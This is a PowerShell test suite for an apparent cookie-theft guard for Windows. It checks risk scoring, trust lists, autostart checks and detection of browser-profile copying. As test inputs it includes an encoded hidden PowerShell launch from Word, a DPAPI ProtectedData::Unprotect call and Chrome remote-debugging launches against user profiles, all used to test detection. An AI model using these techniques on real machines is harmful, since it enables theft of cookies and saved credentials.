# ============================================================
#  Проверка правил: риск процессов, агенты, профили, доверие,
#  повторы, правда о защите, копии, автозапуск, летопись.
#
#  powershell -NoProfile -ExecutionPolicy Bypass -File tests\Rules.Tests.ps1
#
#  Ничего в системе не меняет: данные теста — во временной папке,
#  событие для просьб — в своём (Local\) пространстве имён.
#  Проверки с настоящими файлами (ffmpeg, esbuild, Linza) идут, только
#  если такие файлы есть на этом компьютере.
# ============================================================
param([string]$Root = (Split-Path -Parent $PSScriptRoot))
$ErrorActionPreference = 'Continue'
# Рабочая папка теста — во временной папке, не в репозитории
$work = Join-Path ([IO.Path]::GetTempPath()) 'cookieguard-rules-test'
if (Test-Path $work) { Remove-Item -Recurse -Force $work }
New-Item -ItemType Directory -Force $work | Out-Null

. (Join-Path $Root 'lib\Core.ps1')
. (Join-Path $Root 'lib\Checks.ps1')
. (Join-Path $Root 'lib\Trust.ps1')
. (Join-Path $Root 'lib\Monitor.ps1')
. (Join-Path $Root 'lib\Hosts.ps1')
. (Join-Path $Root 'lib\Protect.ps1')
# данные теста — в своей папке, не в ProgramData
function Get-CgDataRoot { $work }

$fail = 0
function Check([string]$Name, [bool]$Ok, [string]$Got = '') {
    if ($Ok) { "  ok   $Name" } else { $script:fail++; "  FAIL $Name  -> $Got" }
}
function Risk($Path, $Parent = 'explorer.exe', $Cmd = '') {
    $p = [PSCustomObject]@{ Id = 99999; Name = (Split-Path -Leaf $Path); Path = $Path; CommandLine = $Cmd; ParentName = $Parent; ParentPath = ''; Ancestors = @(); Risk = 0; Reasons = @() }
    $p = Measure-CgProcessRisk $p
    [PSCustomObject]@{ Risk = $p.Risk; Level = (Get-CgRiskLevel $p.Risk); Why = ($p.Reasons -join '; ') }
}

'--- path class'
Check 'downloads root'        ((Get-CgPathClass 'E:\Downloads\Linza.exe') -eq 'downloads')
Check 'downloads unpacked'    ((Get-CgPathClass 'C:\Users\x\Downloads\Setup\setup.exe') -eq 'downloads')
Check 'downloads deep project'((Get-CgPathClass 'E:\Downloads\aval\node_modules\@esbuild\win32-x64\esbuild.exe') -eq 'other') (Get-CgPathClass 'E:\Downloads\aval\node_modules\@esbuild\win32-x64\esbuild.exe')
Check 'temp still temp'       ((Get-CgPathClass 'C:\Users\x\AppData\Local\Temp\a\b.exe') -eq 'temp')

'--- process risk (real files where present)'
$ff = 'C:\Users\EgorN\AppData\Local\Microsoft\WinGet\Links\ffmpeg.exe'
if (Test-Path $ff) { $r = Risk $ff 'node.exe'; Check "ffmpeg unsigned = NOTE ($($r.Risk))" ($r.Level -in 'NOTE','OK') $r.Why }
$es = 'E:\Downloads\aval\node_modules\@esbuild\win32-x64\esbuild.exe'
if (Test-Path $es) { $r = Risk $es 'node.exe'; Check "esbuild deep in Downloads = NOTE ($($r.Risk))" ($r.Level -in 'NOTE','OK') $r.Why }
$lz = 'E:\Downloads\Linza.exe'
if (Test-Path $lz) { $r = Risk $lz 'chrome.exe'; Check "Linza in Downloads root = WARN, not CRIT ($($r.Risk))" ($r.Level -eq 'WARN') $r.Why }
# синтетика: неподписанный файл в Temp, свежий — статические признаки, максимум WARN
$tmpExe = Join-Path (Join-Path $env:LOCALAPPDATA "Temp") ('cgtest-' + [guid]::NewGuid().ToString('n').Substring(0,6) + '.exe')
[IO.File]::WriteAllBytes($tmpExe, [byte[]](0x4D,0x5A) + (New-Object byte[] 200))
$r = Risk $tmpExe 'explorer.exe'; Check "fresh unsigned in Temp capped at WARN ($($r.Risk))" ($r.Level -eq 'WARN') $r.Why
# поведение по-прежнему даёт CRIT
$r = Risk 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' 'winword.exe' 'powershell -nop -w hidden -enc SQBFAFgA'
Check "powershell -enc from Word = CRIT ($($r.Risk))" ($r.Level -eq 'CRIT') $r.Why
# Inno Setup
$innoDir = Join-Path (Join-Path $env:LOCALAPPDATA "Temp") 'is-AB12C.tmp'; New-Item -ItemType Directory -Force $innoDir | Out-Null
$inno = Join-Path $innoDir '1.2.26.2925.tmp'; [IO.File]::WriteAllBytes($inno, [byte[]](0x4D,0x5A) + (New-Object byte[] 200))
$r = Risk $inno '1.2.26.2925.exe'; Check "Inno Setup helper = NOTE ($($r.Risk))" ($r.Level -in 'NOTE','OK') $r.Why
$r = Risk $inno 'other.exe'; Check "same .tmp from another parent stays WARN ($($r.Risk))" ($r.Level -eq 'WARN') $r.Why
Remove-Item -Recurse -Force $innoDir, $tmpExe -ErrorAction SilentlyContinue

'--- DPAPI agent rule'
function FakeEv($Img, $Cmd, $Parent = 'C:\Windows\explorer.exe') {
    $x = "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><EventData><Data Name='NewProcessName'>$([Security.SecurityElement]::Escape($Img))</Data><Data Name='CommandLine'>$([Security.SecurityElement]::Escape($Cmd))</Data><Data Name='ParentProcessName'>$([Security.SecurityElement]::Escape($Parent))</Data><Data Name='NewProcessId'>0x1234</Data></EventData></Event>"
    $o = [PSCustomObject]@{ TimeCreated = (Get-Date); Xml = $x }
    $o | Add-Member -MemberType ScriptMethod -Name ToXml -Value { $this.Xml }
    $o
}
$st = [PSCustomObject]@{ Seen = @{}; Agents = (New-CgAgentsState); DebugFresh = 0; Suspects = @{}; Persist = $false }
$ngen = 'C:\Windows\Microsoft.NET\Framework\v4.0.30319\ngen.exe'
$ev = FakeEv $ngen '"C:\Windows\Microsoft.NET\Framework\v4.0.30319\ngen.exe" uninstall "C:\WINDOWS\assembly\NativeImages_v4.0.30319_32\System.Secuf6e8dc94#\33663b3cebe6551bc0c6b6a5779f8199\System.Security.Cryptography.ProtectedData.ni.dll" /noroot /LegacyServiceBehavior' 'C:\Windows\Microsoft.NET\Framework\v4.0.30319\ngentask.exe'
$r = Resolve-CgProcCreateEvent $st $ev; Check 'ngen uninstall ProtectedData.ni.dll = silent' ($null -eq $r) "$($r.Severity) $($r.Title)"
$ev = FakeEv 'C:\Tools\x.exe' 'x.exe "C:\a\System.Security.Cryptography.ProtectedData.dll"'
$r = Resolve-CgProcCreateEvent $st $ev; Check 'dll path alone = silent' ($null -eq $r) "$($r.Severity) $($r.Title)"
$ev = FakeEv 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' 'powershell -c "Add-Type -AssemblyName System.Security; [Security.Cryptography.ProtectedData]::Unprotect($b,$null,0)"'
$r = Resolve-CgProcCreateEvent $st $ev; Check 'powershell ProtectedData::Unprotect = WARN' ($r -and $r.Severity -eq 'WARN') "$($r.Severity) $($r.Title)"
$ev = FakeEv 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' 'powershell -c "Add-Type -Path C:\x\System.Security.dll; [System.Security.Cryptography.ProtectedData]::Unprotect($b,$null,0)"'
$r = Resolve-CgProcCreateEvent $st $ev; Check 'Add-Type -Path dll + Unprotect still caught' ($r -and $r.Severity -eq 'WARN') "$($r.Severity) $($r.Title)"

'--- debug port profiles'
$base = Join-Path $work 'prof'
$fresh = Join-Path $base 'fresh'; New-Item -ItemType Directory -Force (Join-Path $fresh 'Default') | Out-Null
Set-Content (Join-Path $fresh 'Local State') '{}'; Set-Content (Join-Path $fresh 'Default\Login Data') 'x'
$cmd = "`"C:/Program Files/Google/Chrome/Application/chrome.exe`" --headless=new --remote-debugging-port=9333 --user-data-dir=$fresh about:blank"
$dp = Get-CgDebugProfile $cmd (Get-Date).AddSeconds(-30)
Check "udd parsed without the 'about:blank' tail" ($dp.Udd -eq $fresh) $dp.Udd
Check 'fresh profile = fresh' ($dp.Kind -eq 'fresh') $dp.Kind
$cmd2 = "chrome.exe --remote-debugging-port=1 --user-data-dir=C:/Users/x/AppData/Local/Google/Chrome/User Data"
Check 'real profile (forward slashes) = real' ((Get-CgDebugProfile "chrome.exe --user-data-dir=`"C:/Users/x/AppData/Local/Google/Chrome/User Data`" --remote-debugging-port=1").Kind -eq 'real')
Check 'no udd = real' ((Get-CgDebugProfile 'chrome.exe --remote-debugging-port=9222').Kind -eq 'real')
$ev = FakeEv 'C:\Program Files\Google\Chrome\Application\chrome.exe' $cmd 'C:\Program Files\nodejs\node.exe'
$r = Resolve-CgProcCreateEvent $st $ev; Check 'fresh debug launch = no event, counted' (($null -eq $r) -and $st.DebugFresh -eq 1) "$r / $($st.DebugFresh)"
# скопированный профиль: время записи раньше создания
$cp = Join-Path $base 'copied'; New-Item -ItemType Directory -Force (Join-Path $cp 'Default') | Out-Null
Set-Content (Join-Path $cp 'Local State') '{}'; $ld = Join-Path $cp 'Default\Login Data'; Set-Content $ld 'x'
(Get-Item $ld).LastWriteTime = (Get-Date).AddDays(-3)
$dp = Get-CgDebugProfile ("chrome.exe --remote-debugging-port=1 --user-data-dir=$cp") (Get-Date)
Check 'copied profile = copied CRIT' ($dp.Kind -eq 'copied' -and $dp.Sev -eq 'CRIT') "$($dp.Kind) $($dp.Sev)"
# копия с сохранёнными временами (robocopy /COPY:DAT): файл старше папки
$cp2 = Join-Path $base 'robo'; New-Item -ItemType Directory -Force (Join-Path $cp2 'Default') | Out-Null
Set-Content (Join-Path $cp2 'Local State') '{}'; $ld2 = Join-Path $cp2 'Default\Cookies'; Set-Content $ld2 'x'
$old = (Get-Date).AddDays(-200); (Get-Item $ld2).CreationTime = $old; (Get-Item $ld2).LastWriteTime = (Get-Date).AddMinutes(-1)
Check 'robocopy-style copy detected' (@(Get-CgProfileCopyMarks $cp2).Count -ge 1)
# постоянный профиль автотестов: заметка, один раз
$used = Join-Path $base 'used'; New-Item -ItemType Directory -Force (Join-Path $used 'Default') | Out-Null
Set-Content (Join-Path $used 'Local State') '{}'
$dp = Get-CgDebugProfile ("chrome.exe --remote-debugging-port=1 --user-data-dir=$used") (Get-Date).AddMinutes(5)
Check 'reused automation profile = NOTE' ($dp.Kind -eq 'used' -and $dp.Sev -eq 'NOTE') "$($dp.Kind) $($dp.Sev)"
Check 'used: first time shown' (-not (Test-CgDebugQuiet $st $dp ''))
Check 'used: second time quiet' (Test-CgDebugQuiet $st $dp '')

'--- copy sweep helpers'
Check 'profile root found from Default\Login Data' ((Get-CgProfileRoot (Join-Path $fresh 'Default\Login Data')) -eq $fresh)
Check 'browser-made profile has no copy marks' (@(Get-CgProfileCopyMarks $fresh).Count -eq 0)
$loose = Join-Path $work 'loose'; New-Item -ItemType Directory -Force $loose | Out-Null; Set-Content (Join-Path $loose 'Cookies') 'x'
Check 'loose Cookies file has no profile root' (-not (Get-CgProfileRoot (Join-Path $loose 'Cookies')))
# рендер в картинки стёр свой профиль раньше, чем обход его осмотрел
$wiped = Join-Path $work 'shoot-AbC123'
Check 'wiped throwaway profile: Default\Login Data is quiet' (Test-CgGoneProfileFile (Join-Path $wiped 'Default\Login Data'))
Check 'wiped throwaway profile: Profile 2\Network\Cookies is quiet' (Test-CgGoneProfileFile (Join-Path $wiped 'Profile 2\Network\Cookies'))
Check 'deleted flat copy still counts' (-not (Test-CgGoneProfileFile (Join-Path $wiped 'Login Data')))
Check 'existing profile file is not "gone"' (-not (Test-CgGoneProfileFile (Join-Path $fresh 'Default\Login Data')))

'--- repeat memory'
Check 'first WARN shown'      (-not (Test-CgRepeat 'proc|a' 'WARN'))
Check 'same WARN quiet'       (Test-CgRepeat 'proc|a' 'WARN')
Check 'escalation to CRIT shown' (-not (Test-CgRepeat 'proc|a' 'CRIT'))
Save-CgRepeatMap -Force
$script:CgRepeat = $null
Check 'memory survives reload' (Test-CgRepeat 'proc|a' 'WARN')
Check 'file stamp includes size' ((Get-CgFileStamp $ld) -match '\|\d+\|\d+$') (Get-CgFileStamp $ld)

'--- trust'
$tf = Join-Path $work 'tool.exe'; [IO.File]::WriteAllBytes($tf, [byte[]](1,2,3))
$res = Add-CgTrust -Type 'file' -Path $tf -Scope 'exact' -Note 't'
Check 'exact trust added' ($res.Ok) $res.Message
Check 'exact trust matches' ([bool](Test-CgTrustedFile $tf))
Start-Sleep -Milliseconds 50
[IO.File]::WriteAllBytes($tf, [byte[]](9,9,9,9))
Check 'replaced file no longer trusted' (-not (Test-CgTrustedFile $tf))
# сторож видит доверие, добавленное другим процессом: пишем файл напрямую
$list = @(Get-CgTrustList)
$list += [PSCustomObject]@{ Type = 'file'; Scope = 'folder'; Key = "folder:$work\other"; Folder = "$work\other"; Label = 'x'; Note = ''; Added = (Get-Date).ToString('o') }
$json = $list | ConvertTo-Json -Depth 5; [IO.File]::WriteAllText((Get-CgTrustPath), $json, [Text.UTF8Encoding]::new($true))
$script:CgTrustCheckedAt = [datetime]::MinValue
Check 'trust written by another process is seen without restart' ([bool](Test-CgTrustedFile "$work\other\a.exe"))
$opts = @(Get-CgTrustOptions $tf '' 'C:\Program Files\nodejs\node.exe' 'node.exe' @())
Check 'unsigned program: first option is this file' ($opts[0].Scope -eq 'exact') (($opts | ForEach-Object Scope) -join ',')

'--- trust: autostart entry (3.3.1)'
$ps = Join-Path $env:windir 'System32\WindowsPowerShell\v1.0\powershell.exe'
$scr = Join-Path $work 'sweep.ps1'; Set-Content -LiteralPath $scr 'Write-Output 1' -Encoding UTF8
$cmd = "powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File `"$scr`""
$ref = [PSCustomObject]@{ Source = 'Планировщик: \Sweep'; Name = '\Sweep'; Command = $cmd; Exe = $ps }
Check 'autostart: nobody trusted it yet' ($null -eq (Test-CgAutorunTrust $ref))
$pr = Get-CgAutorunPrint $cmd $ps
Check 'print: interpreter by signature, script by hash' (@($pr.Files).Count -eq 2 -and $pr.Files[0].Print -like 'sig:*' -and $pr.Files[1].Print -like 'sha:*') (($pr.Files | ForEach-Object Print) -join ' | ')
$res = Add-CgTrust -Type 'autorun' -Where "$($ref.Source)|$($ref.Name)" -Command $cmd -Hash $pr.Hash -Files $pr.Files -Label $ref.Name -Note 'моя'
Check 'autostart trust added' ($res.Ok) $res.Message
Reset-CgTrustCache
$at = Test-CgAutorunTrust $ref
Check 'autostart trust holds after reload' ($at -and $at.Ok) "$($at.Why)"
Check 'trust view describes the files' (@(Get-CgTrustView | Where-Object { $_.Type -eq 'autorun' -and $_.Covers -match 'sweep\.ps1 \(отпечаток' }).Count -eq 1)
$other = [PSCustomObject]@{ Source = 'Планировщик: \Other'; Name = '\Other'; Command = $cmd; Exe = $ps }
Check 'same command in another task is not trusted' ($null -eq (Test-CgAutorunTrust $other))
$f1 = New-CgFinding 'CRIT' 'Автозапуск' '[Задача] \Sweep' 'd' $ps -Target ([PSCustomObject]@{ Kind = 'task'; Source = $ref.Source; Path = $ref.Name; Name = $ref.Name; Command = $cmd; File = $ps })
$f2 = New-CgFinding 'CRIT' 'Автозапуск' '[Задача] \Other' 'd' $ps -Target ([PSCustomObject]@{ Kind = 'task'; Source = $other.Source; Path = $other.Name; Name = $other.Name; Command = $cmd; File = $ps })
$psTrust = Add-CgTrust -Type 'file' -Path $ps -Scope 'exact' -Note 'old habit'
$out = @(Set-CgTrustOnFindings @($f1, $f2))
Check 'trusted autostart finding becomes OK' ($out[0].Severity -eq 'OK') $out[0].Severity
Check 'trusting powershell.exe does not cover other autostart scripts' ($out[1].Severity -eq 'CRIT') $out[1].Severity
$null = Remove-CgTrust -Type 'file' -Key $psTrust.Entry.Key
Start-Sleep -Milliseconds 50
Add-Content -LiteralPath $scr 'Write-Output 2'
$at = Test-CgAutorunTrust $ref
Check 'changed script: trust stops and says why' ($at -and -not $at.Ok -and $at.Why -match 'изменился файл sweep\.ps1') "$($at.Ok) $($at.Why)"
$ref2 = [PSCustomObject]@{ Source = $ref.Source; Name = $ref.Name; Command = "$cmd -Extra"; Exe = $ps }
$at = Test-CgAutorunTrust $ref2
Check 'changed command: trust stops and says why' ($at -and -not $at.Ok -and $at.Why -match 'изменилась команда') "$($at.Ok) $($at.Why)"
$tp = Get-CgTrustPath
(Get-Item -LiteralPath $tp).IsReadOnly = $true
$res = Add-CgTrust -Type 'finding' -Key 'x|y' -Label 'y'
(Get-Item -LiteralPath $tp).IsReadOnly = $false
Check 'unsaved trust is reported, not claimed' (-not $res.Ok -and $res.Message -match 'не сохранился') "$($res.Ok) $($res.Message)"


'--- protection truth: the guard''s report (3.3)'
$isAdmin = Test-CgAdmin
# Задача, которой нет: с правами — «нет», без прав — «узнать нельзя»
$tt = Test-CgTask 'CookieGuard Test Task That Does Not Exist'
if ($isAdmin) { Check 'missing task as admin = false' ($tt -eq $false) "$tt" }
else { Check 'missing task without admin = unknown, not false' ($null -eq $tt) "$tt" }

# Отчёт сторожа: свежий — берётся там, где своего ответа нет
$allOn = @('guard','alive','watchdog','fsaudit','sacl','procaudit','hosts','net','agents','seclog','history') | ForEach-Object { [ordered]@{ Key = $_; On = $true; Note = "note-$_" } }
function Write-FakeReport([datetime]$At, $Parts, $Files = @()) {
    $o = [ordered]@{ Schema = 1; At = $At.ToString('o'); Pid = 4242; CodeStamp = 1; App = '3.3.0'; Reason = 'tick'; AutoProtect = $true; Parts = @($Parts); Files = @($Files); Healed = @(); KeyReaudits = 7 }
    [IO.File]::WriteAllText((Get-CgProtectReportPath), (ConvertTo-Json -InputObject ([PSCustomObject]$o) -Depth 5), [Text.UTF8Encoding]::new($false))
}
Write-FakeReport (Get-Date) $allOn @([ordered]@{ Path = 'C:\x\User Data\Default\Network\Cookies'; Browser = 'Chrome'; Audited = $true }, [ordered]@{ Path = 'C:\x\User Data\Local State'; Browser = 'Chrome'; Audited = $false })
$rep = Read-CgProtectReport
Check 'fresh report is read' ($null -ne $rep -and $rep.Parts.ContainsKey('sacl') -and $rep.KeyReaudits -eq 7)
$st = @(Get-CgProtectStatus)
$sacl = $st | Where-Object Key -eq 'sacl'
if (-not $isAdmin) {
    Check 'sacl unknown locally -> taken from guard' ($sacl.On -eq $true -and $sacl.Source -eq 'guard') "$($sacl.On) $($sacl.Source)"
    $gp = $st | Where-Object Key -eq 'guard'
    Check 'guard task invisible without admin -> taken from guard' ($gp.On -eq $true -and $gp.Source -eq 'guard') "$($gp.On) $($gp.Source)"
    Check 'guard note travels with the answer' ($sacl.Note -eq 'note-sacl') $sacl.Note
}
$alive = $st | Where-Object Key -eq 'alive'
Check 'heartbeat part stays local (window can read it)' ($alive.Source -eq 'local') $alive.Source
$fv = Get-CgAuditFileView
if (-not $isAdmin) {
    Check 'file view from guard report' ($fv.Source -eq 'guard' -and @($fv.Rows).Count -eq 2) "$($fv.Source) $(@($fv.Rows).Count)"
    $ls = @($fv.Rows | Where-Object File -eq 'Local State')[0]
    Check 'Local State row: key, whole browser, not audited first' ($ls.What -eq 'ключ шифрования' -and $ls.Profile -eq 'весь браузер' -and $fv.Rows[0].Audited -eq $false) "$($ls.What) / $($ls.Profile)"
    $ck = @($fv.Rows | Where-Object File -eq 'Cookies')[0]
    Check 'Cookies row: profile Default' ($ck.Profile -eq 'Default' -and $ck.What -eq 'cookie') "$($ck.Profile) / $($ck.What)"
    $au = Get-CgFsAuditState
    Check 'fs audit without admin = guard answer' ($au.On -eq $true -and $au.Source -eq 'guard') "$($au.On) $($au.Source)"
}
# Отчёт старше двух с половиной минут — не ответ
Write-FakeReport ((Get-Date).AddMinutes(-10)) $allOn
Check 'stale report ignored' ($null -eq (Read-CgProtectReport))
Check 'stale report readable on purpose (-AnyAge)' ($null -ne (Read-CgProtectReport -AnyAge))
if (-not $isAdmin) {
    $sacl2 = @(Get-CgProtectStatus) | Where-Object Key -eq 'sacl'
    Check 'stale report: sacl unknown, source none' ($null -eq $sacl2.On -and $sacl2.Source -eq 'none') "$($sacl2.On) $($sacl2.Source)"
}
# Битый файл — не ответ и не падение
[IO.File]::WriteAllText((Get-CgProtectReportPath), '{ not json')
Check 'broken report ignored' ($null -eq (Read-CgProtectReport))
Remove-Item -LiteralPath (Get-CgProtectReportPath) -Force

'--- heal request channel'
$evName = 'Local\CookieGuard.Test.' + [guid]::NewGuid().ToString('N').Substring(0, 8)
Check 'no listener -> request not delivered' (-not (Send-CgHealRequest -Name $evName -AnyOwner))
$ev = New-CgHealSignal -Name $evName
Check 'listener created' ($null -ne $ev)
if ($ev) {
    Check 'nothing asked yet' (-not $ev.WaitOne(0))
    Check 'request delivered' (Send-CgHealRequest -Name $evName -AnyOwner)
    Check 'listener sees the request' ($ev.WaitOne(0))
    Check 'request is consumed once (auto reset)' (-not $ev.WaitOne(0))
    Check 'listener detectable' (Test-CgHealSignal -Name $evName -AnyOwner)
    if (-not $isAdmin) {
        # событие, созданное обычным пользователем, — не сторожа
        Check 'window refuses an event a user created' (-not (Send-CgHealRequest -Name $evName))
        Check 'window does not count it as the guard' (-not (Test-CgHealSignal -Name $evName))
    }
    $ev.Dispose()
}
# Имя в Global\ заняли раньше сторожа — сторож его не берёт и поднимает тревогу
if (-not $isAdmin) {
    $gName = 'Global\CookieGuard.Test.' + [guid]::NewGuid().ToString('N').Substring(0, 8)
    $squat = New-Object System.Threading.EventWaitHandle($false, [System.Threading.EventResetMode]::AutoReset, $gName)
    $g2 = New-CgHealSignal -Name $gName
    Check 'guard refuses a squatted Global name' ($null -eq $g2 -and $script:CgHealSquatted) "$g2 / $script:CgHealSquatted"
    if ($g2) { $g2.Dispose() }
    $squat.Dispose()
}

'--- key watch: Local State back under audit on the same tick'
$ksDir = Join-Path $work 'ud'; New-Item -ItemType Directory -Force $ksDir | Out-Null
$ks = Join-Path $ksDir 'Local State'; Set-Content $ks '{}'
$script:fakeAudited = $true; $script:setCalls = 0
function Test-CgFileAudited { param([string]$Path) return $script:fakeAudited }
function Set-CgCookieAuditRules { param([string[]]$Paths) $script:setCalls++; return @($Paths).Count }
$tg = @([PSCustomObject]@{ Path = $ks; Browser = 'Chrome' })
Check 'first sight only remembers' ((Invoke-CgKeyWatch $tg) -eq 0 -and $script:setCalls -eq 0)
(Get-Item $ks).LastWriteTime = (Get-Date).AddSeconds(5); $script:fakeAudited = $false
Check 'rewritten without audit -> re-audited' ((Invoke-CgKeyWatch $tg) -eq 1 -and $script:setCalls -eq 1) "$script:setCalls"
Check 'unchanged -> nothing to do' ((Invoke-CgKeyWatch $tg) -eq 0 -and $script:setCalls -eq 1)
(Get-Item $ks).LastWriteTime = (Get-Date).AddSeconds(9); $script:fakeAudited = $true
Check 'rewritten but rule kept -> untouched' ((Invoke-CgKeyWatch $tg) -eq 0 -and $script:setCalls -eq 1)
Remove-Item Function:\Test-CgFileAudited, Function:\Set-CgCookieAuditRules -ErrorAction SilentlyContinue
. (Join-Path $Root 'lib\Protect.ps1')

'--- scan: copies of the cookie database'
$oldTemp = $env:TEMP
$env:TEMP = Join-Path $work 'tmpscan'
New-Item -ItemType Directory -Force $env:TEMP | Out-Null
# 1) профиль, созданный браузером: Local State рядом, времена честные
$bp = Join-Path $env:TEMP 'slate-chrome-AbC123'; New-Item -ItemType Directory -Force (Join-Path $bp 'Default\Network') | Out-Null
Set-Content (Join-Path $bp 'Local State') '{}'; Set-Content (Join-Path $bp 'Default\Network\Cookies') 'x'; Set-Content (Join-Path $bp 'Default\Login Data') 'x'
# 2) скопированный профиль: время записи раньше создания
$cp3 = Join-Path $env:TEMP 'grab'; New-Item -ItemType Directory -Force (Join-Path $cp3 'Default\Network') | Out-Null
Set-Content (Join-Path $cp3 'Local State') '{}'; $cc = Join-Path $cp3 'Default\Network\Cookies'; Set-Content $cc 'x'
(Get-Item $cc).LastWriteTime = (Get-Date).AddDays(-2)
# 3) отдельный файл базы без профиля
$lo = Join-Path $env:TEMP 'out'; New-Item -ItemType Directory -Force $lo | Out-Null; Set-Content (Join-Path $lo 'Login Data') 'x'
$cf = @(Get-CgCopyFindings | Where-Object { "$($_.Path)$($_.Detail)" -like "*$($env:TEMP)*" })
$env:TEMP = $oldTemp
$crit = @($cf | Where-Object Severity -eq 'CRIT')
Check 'browser-made profile is not CRIT' (-not @($crit | Where-Object { "$($_.Path)" -like "*slate-chrome*" }).Count) (($crit | ForEach-Object Title) -join '; ')
Check 'browser-made profiles: one NOTE' (@($cf | Where-Object { $_.Severity -eq 'NOTE' -and $_.Title -like 'Профили браузера, созданные программами*' }).Count -eq 1)
Check 'copied profile = one CRIT for the profile' (@($crit | Where-Object { "$($_.Path)" -like '*\grab' }).Count -eq 1) (($crit | ForEach-Object Path) -join '; ')
Check 'loose Login Data = CRIT' (@($crit | Where-Object { "$($_.Path)" -like '*\out\Login Data' }).Count -eq 1)

'--- scan: autorun command resolution'
$pse = Resolve-CgCommandExe 'powershell.exe -NoProfile -WindowStyle Hidden -File "C:\x\y.ps1"'
Check 'bare powershell.exe resolves to System32' ($pse -like '*\System32\WindowsPowerShell\v1.0\powershell.exe') $pse
Check 'quoted path kept' ((Resolve-CgCommandExe '"C:\Program Files\X\x.exe" --start-hidden') -eq 'C:\Program Files\X\x.exe')
# правило по-прежнему ловит скрытый интерпретатор в автозапуске — меняется только «файл не найден»

'--- chronicle tail'
$lg = Get-CgDir 'logs'
$evf = Join-Path $lg ('events-{0}.jsonl' -f (Get-Date).ToString('yyyy-MM'))
$sb = New-Object Text.StringBuilder
for ($i = 1; $i -le 2500; $i++) {
    $null = $sb.Append((ConvertTo-Json -Compress -InputObject ([ordered]@{ t = (Get-Date).AddSeconds($i - 3000).ToString('o'); sev = 'WARN'; kind = 'Доступ'; title = "событие $i"; detail = ('x' * 400); proc = 'a.exe'; path = ''; pid = $i; hash = ''; ppath = ''; pname = ''; src = 'guard' })) + "`n")
}
[IO.File]::WriteAllText($evf, $sb.ToString(), [Text.UTF8Encoding]::new($true))
$h = @(Get-CgEventHistory 300)
Check 'history: exactly 300' ($h.Count -eq 300) "$($h.Count)"
Check 'history: newest first' ($h[0].Title -eq 'событие 2500' -and $h[299].Title -eq 'событие 2201') "$($h[0].Title) .. $($h[299].Title)"
$h2 = @(Get-CgEventHistory 5000)
Check 'history: whole small file incl. first line after BOM' ($h2.Count -eq 2500 -and $h2[-1].Title -eq 'событие 1') "$($h2.Count) $($h2[-1].Title)"
$ga = @(Get-CgGuardAccessFindings 7)
Check 'guard chronicle -> access findings grouped' (@($ga | Where-Object { $_.Severity -eq 'WARN' -and $_.Title -like '*a.exe*2500' }).Count -eq 1) (($ga | ForEach-Object Title) -join '; ')

'--- window preferences live with the person'
function Get-CgPrefsPath { Join-Path $work 'prefs\window.json' }
Check 'pref written without the shared data folder' (Set-CgPref 'Lang' 'en')
Check 'pref read back' ((Get-CgPref 'Lang') -eq 'en')
Check 'language follows the personal pref' ((Get-CgLang) -eq 'en')
Check 'missing pref falls back to default' ((Get-CgPref 'NoSuch' 'd') -eq 'd')

'--- guard loop: one process snapshot instead of WMI per ancestor (3.4)'
$snap = Get-CgProcSnapshot -Fresh
Check 'snapshot has this process' ($snap.ContainsKey([int]$PID))
$me = Get-CgLiveProc $PID
$myParent = [int](Get-CimInstance Win32_Process -Filter "ProcessId=$PID").ParentProcessId
Check 'live proc from snapshot: path' ($me -and $me.Path -like '*powershell*.exe') "$($me.Path)"
Check 'live proc from snapshot: parent same as WMI says' ($me.ParentId -eq $myParent) "$($me.ParentId) vs $myParent"
Check 'live proc: gone process -> null' ($null -eq (Get-CgLiveProc 999999))
$sw = [Diagnostics.Stopwatch]::StartNew()
$all = @($snap.Keys | Select-Object -First 60)
foreach ($x in $all) { $null = Get-CgLiveProc $x }
Check '60 lookups under 3 s (were ~11 s)' ($sw.ElapsedMilliseconds -lt 3000) "$($sw.ElapsedMilliseconds) ms"
Check 'path from command: quoted' ((Get-CgPathFromCommand ('"{0}" -NoProfile' -f (Get-CgPsExe))) -eq (Get-CgPsExe))
Check 'path from command: bare name is not a path' ((Get-CgPathFromCommand 'powershell.exe -c 1') -eq '')
Check 'path from command: missing file' ((Get-CgPathFromCommand 'C:\nope\x.exe -a') -eq '')
$ld = [PSCustomObject]@{ Load = (New-CgLoad) }
$ld.Load.Passes = 4; $ld.Load.TotalMs = 400; $ld.Load.MaxMs = 250; $ld.Load.LagSec = 42
$lp = Pop-CgLoad $ld
Check 'load: average and max' ($lp.AvgMs -eq 100 -and $lp.MaxMs -eq 250) "$($lp.AvgMs) $($lp.MaxMs)"
Check 'load: counters reset, lag kept' ($ld.Load.Passes -eq 0 -and $ld.Load.LagSec -eq 42)

'--- own processes: scripts\ path (3.4)'
$ps = Get-CgPsExe
$sd = Join-Path (Get-CgRoot) 'scripts'
$wd = '"{0}" -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File "{1}\Watchdog.ps1"' -f $ps, $sd
Check 'own watchdog from scheduler' (Test-CgOwnTaskProcess 'powershell.exe' $wd 'svchost.exe')
Check 'own guard with -AutoNeutralize' (Test-CgOwnTaskProcess 'powershell.exe' ('"{0}" -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File "{1}\Guard-Service.ps1" -AutoNeutralize' -f $ps, $sd) 'svchost.exe')
Check 'cleanup started by the guard' (Test-CgOwnTaskProcess 'powershell.exe' ('{0} -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File "{1}\Clean-DirAudit.ps1" -Quiet' -f $ps, $sd) 'powershell.exe')
Check 'watchdog started by powershell is not ours' (-not (Test-CgOwnTaskProcess 'powershell.exe' $wd 'powershell.exe'))
Check 'other script in scripts\ is not ours' (-not (Test-CgOwnTaskProcess 'powershell.exe' ($wd -replace 'Watchdog', 'Evil') 'svchost.exe'))
$own = Measure-CgProcessRisk ([PSCustomObject]@{ Id = 9; Name = 'powershell.exe'; Path = ''; CommandLine = $wd; ParentName = 'svchost.exe'; ParentPath = ''; Ancestors = @(); Risk = 0; Reasons = @() })
Check 'own watchdog scores 0' ($own.Risk -eq 0) "$($own.Risk) $($own.Reasons -join '; ')"
$blind = Measure-CgProcessRisk ([PSCustomObject]@{ Id = $PID; Name = 'x.exe'; Path = ''; CommandLine = ''; ParentName = 'svchost.exe'; ParentPath = ''; Ancestors = @(); Risk = 0; Reasons = @() })
